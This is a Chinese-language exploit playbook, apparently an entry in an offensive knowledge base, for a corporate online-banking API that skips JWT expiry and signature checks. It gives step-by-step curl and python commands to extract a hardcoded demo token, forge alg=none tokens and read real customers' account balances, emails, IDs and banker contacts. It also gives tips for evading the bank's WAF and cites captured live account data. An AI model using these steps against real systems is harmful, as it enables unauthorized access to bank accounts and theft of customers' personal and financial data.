# OBE 企业网银 acuerdo BFF：JWT alg=none 空签名 = 任意身份伪造（未授权读企业账户与 PII）

## 结论（一句话）
`/obe/modulos/bff-obe-acuerdo-cuenta-corriente/api/v1.0/*` 的鉴权层**只解 JWT 明文声明，既不校验 exp，也不校验签名**：
- 公开 SPA bundle 里硬编码的过期演示 JWT 可直接用；
- 把 header 改成 `{"alg":"none","typ":"JWT"}`、签名段留空，服务端照样放行 → `usuario` / `cuitEmpresaSeleccionada` 等身份字段可任意改写，**等价于任意身份伪造**；
- 无 `Authorization` 时 `401/0B`，证明鉴权层存在，问题出在令牌校验实现，而不是端点本身公开。

## 与既有条目 kb1045 的关系（重要）
kb1045（`obe-module-bff-jwt-exp-not-validated-demo-token`）记录的是同族缺陷「模块 BFF 不校验 exp」，当时 alg=none / 空签名 / 改 payload 一律 401（alg=none 还被打到 F5 ASM 9819B 拦截页），因此把边界写成「只能重放既有演示身份，不能伪造」。
**本条修正该边界**：在 cuenta-corriente BFF 上 alg=none + 空签名返回 200，且同一条链路还能读到 PII（邮箱 / id_persona / 客户经理 / 分段）。复现差异见「失败与误判」第 3 条。

## 前置条件
- 目标为 OBE 系企业网银：SPA 在 `/obe/`，模块 API 在 `/obe/modulos/<modulo>/api/v1.0/`。
- 公网可达，**零账号、零 Cookie、零 Authorization**。
- 执行机直连：`curl --noproxy '*'`；python 用 `requests.Session().trust_env=False`。挂代理会拿到代理页，造成假 200 / 假 401。
- 限速 ≥3s/请求，全程只 GET。
- 伦理/合规：返回的是真实客户金融数据，只做最小取证（账户后四位、余额量级），不要在本地留存明文 PII。

## 第 1 步：从公开 bundle 取 bffBaseUrl、端点清单与演示 JWT
```bash
HOST=empresas.example.com
BASE="https://$HOST"

# 1.1 BFF 基址
curl -sS --noproxy '*' "$BASE/obe/modulos/acuerdo-cuenta-corriente/assets/settings.json"
# → {"bffBaseUrl":"https://empresas.example.com/obe/modulos/bff-obe-acuerdo-cuenta-corriente/api/", ...}

# 1.2 主 chunk（本例约 5.6MB）：端点表 + 硬编码演示令牌
curl -sS --noproxy '*' "$BASE/obe/modulos/acuerdo-cuenta-corriente/414.js" -o 414.js
grep -oE '"(Get[A-Za-z]+|Obtener[A-Za-z]+|Validar[A-Za-z]+)"\s*:\s*"v[0-9.]+/[A-Za-z]+"' 414.js | sort -u
grep -oE 'eyJhbGciOiJIUzI1NiJ9\.[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+' 414.js | sort -u
# 本例端点：GetListadoCuentasVista / GetCorreoElectronicoCliente / GetIdPersona /
#           ObtenerEjecutivoAsignado / ValidarSegmento / GetComprobante ...（约 30 个）
```
解 payload 看身份与 exp（过期与否都不影响利用）：
```python
import base64, json
p = "<payload>"
p += "=" * (-len(p) % 4)
print(json.loads(base64.urlsafe_b64decode(p)))
# 典型声明：usuario=test0506, exp=1708456444, cuitEmpresaSeleccionada=<CUIT>
```

## 第 2 步：基线（证明鉴权层存在）
```bash
BFF="$BASE/obe/modulos/bff-obe-acuerdo-cuenta-corriente/api/v1.0"
curl -sS --noproxy '*' -i "$BFF/GetListadoCuentasVista" -H 'Accept: application/json'
# 期望：HTTP/1.1 401 Unauthorized，Content-Length: 0
```

## 第 3 步：重放过期演示令牌（读真实企业账户）
```bash
JWT='<DEMO_JWT_FROM_414.js>'   # exp 已过期数年
curl -sS --noproxy '*' -i \
  -H "Authorization: Bearer $JWT" \
  -H 'Accept: application/json' \
  -H "Referer: https://$HOST/obe/" \
  "$BFF/GetListadoCuentasVista"
```
判据：`200` + JSON 数组，元素含
```
identificador_unificado（形如 017-18635-1，分支-账户-校验位）
saldo（余额，字符串，可到九位数）
estado.descripcion（NORMAL 等） / tipo.descripcion（CUENTAS CORRIENTES）
fecha_alta / clase{...}
```
> 本环境取证值（脱敏）：<CORPORATE_CUSTOMER>（CUIT <REDACTED>）名下 3 个账户，
> 017-18635-1 余额 106,666,525.09 ARS，另两个 0；状态 NORMAL。

## 第 4 步：alg=none 空签名 → 身份可伪造（核心判据）
```bash
# header 换 none、payload 原样（可改 usuario / cuitEmpresaSeleccionada）、签名段留空
NONE_JWT="$(printf '{"alg":"none","typ":"JWT"}' | base64 -w0 | tr '+/' '-_' | tr -d '=').$(printf '%s' "$PAYLOAD_JSON" | base64 -w0 | tr '+/' '-_' | tr -d '=')."
curl -sS --noproxy '*' -i \
  -H "Authorization: Bearer $NONE_JWT" \
  -H 'Accept: application/json' \
  "$BFF/GetListadoCuentasVista"
```
实测：`200`，返回**同一组真实账户** → 签名校验缺失，身份由请求方自述决定。
（改 `cuit` / `usuario` 跨客户越权读取为**待单独复核**的推论，本轮未取证，不要当已证实结论用。）

## 第 5 步：同一条链路的 PII 读取面
```bash
for ep in GetCorreoElectronicoCliente GetIdPersona/1 ObtenerEjecutivoAsignado ValidarSegmento; do
  echo "== $ep"
  curl -sS --noproxy '*' -H "Authorization: Bearer $JWT" -H 'Accept: application/json' "$BFF/$ep"; echo
done
```
实测回显类型：
- `GetCorreoElectronicoCliente` → `{"respuesta":"<REDACTED_EMAIL>"}`（客户注册邮箱）
- `GetIdPersona/1` → `14127599`（id_persona，可接 OBI/移动端 BFF 继续收数据）
- `ObtenerEjecutivoAsignado` → `{"nombre":"...","apellido":"...","mail":"...@<BANK_DOMAIN>","telefono":"..."}`
- `ValidarSegmento` → `{"valido":true,"grupo_segmento":"PJ"}`

## 第 6 步：阴性对照（把「不验签名」钉死）
| 请求 | 结果 | 判读 |
|---|---|---|
| 无 `Authorization` | 401 / 0B | 鉴权层存在 |
| `Bearer garbage` | 401 | 解析层仍在，不是全放行 |
| 另一枚演示令牌（exp=1726796789） | 200，同组账户 | exp 不校验 |
| `alg=none` + 空签名 | **200，同组账户** | 签名不校验（本条核心） |
| 11 个常见 HS256 弱密钥签名 | 全 401 | 不是密钥泄漏，别浪费时间爆破 |
| `GetComprobante/{0,1,999999999,<id>}` | 200 但 PDF 正文只有 `Error al obtener el comprobante No: X` | 无业务数据，不算命中 |
| `GetComprobantexIdAsiento/1` | 500 | 参数语义不对 |

## 失败与误判
1. **所有请求都 200 且 body 是 HTML** → 走了系统代理/fake-ip。加 `--noproxy '*'` / `trust_env=False`。
2. **401 且 `WWW-Authenticate` 提 issuer / invalid signature** → 拿了别的组件（OBI 系是 RS256）的令牌，回本 host `/obe/` bundle 现取。
3. **alg=none 返回约 9.8KB HTML（F5 ASM 拦截页）** → 同目标此前实测出现过（kb1045 阶段），本轮却 200。差异来自请求形态/指纹/时点。处理顺序：先用正常 HS256 令牌把基线跑通（确认端点与路由都对）→ 改 `curl --http1.1` + 浏览器 UA、`--noproxy '*'`、不要用 python 默认 TLS 指纹 → 再试 alg=none。**WAF 页不等于漏洞不存在**，也不等于存在，要拿 200+业务字段说话。
4. **401 + body "401"** → 部分路由对签名错误只回裸 401；换回 GetListadoCuentasVista 这条已验证的端点。
5. **200 但数组为空** → 该演示 usuario 名下无账户，换 bundle 里另一枚令牌（演示账号会按签名的 usuario 过滤数据）。
6. **改 payload 保留原签名 → 401**：正常。不要因此否定「不校验签名」，要用 alg=none 空签名这一组来判。

## 证伪条件
- alg=none 空签名与过期演示令牌都回 401，而只有新签发的合法令牌能 200（说明已补签名+exp 校验）；
- 或者无 `Authorization` 也返回同样的账户数据（那是端点全公开，归到 unauthorized 而不是本类）；
- 或者 alg=none 改 `usuario`/`cuit` 后返回的仍是原演示身份的数据（说明服务端忽略声明、固定映射，伪造不成立）。